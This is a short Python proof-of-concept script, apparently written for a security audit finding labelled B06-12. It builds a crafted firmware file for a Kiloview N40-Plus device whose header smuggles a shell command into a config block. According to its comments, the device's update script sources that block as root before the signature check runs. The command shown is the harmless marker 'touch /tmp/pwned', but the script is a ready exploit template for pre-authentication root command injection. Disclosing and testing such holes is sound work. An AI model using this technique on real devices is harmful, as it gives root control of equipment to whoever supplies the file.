#!/usr/bin/env python3
"""Build a crafted N40-Plus "firmware" file whose plaintext header carries a shell command.

Static / derived PoC for B06-12. The injected command is the harmless marker
`touch /tmp/pwned`; it is executed by /usr/bin/process-firmware:91 (`source
/tmp/.firmware_header`) in the initramfs, as root, BEFORE the kilofirm --sign check
(process-firmware:112 / :175). Nothing in this script executes anything by itself.

Usage: python3 build_header.py crafted.bin
"""
import sys

HEADER = """#>>BEGIN-FIRMWARE-CHECK<<
KILOFIRM="wukong"
FIRMTYPE="firmware"
PRODUCT="N40Plus"
OEM="kiloview"
ALLOW_OEM="kiloview"
touch /tmp/pwned
CHA="00000000000000000000000000000000"
SIGN="00000000000000000000000000000000"
#>>END-FIRMWARE-CHECK<<
"""

out = sys.argv[1] if len(sys.argv) > 1 else "crafted.bin"
with open(out, "wb") as f:
    f.write(HEADER.encode("ascii"))
    f.write(b"\x00" * 1024)  # arbitrary payload; never reached (sign check fails at :177)
print("wrote", out)
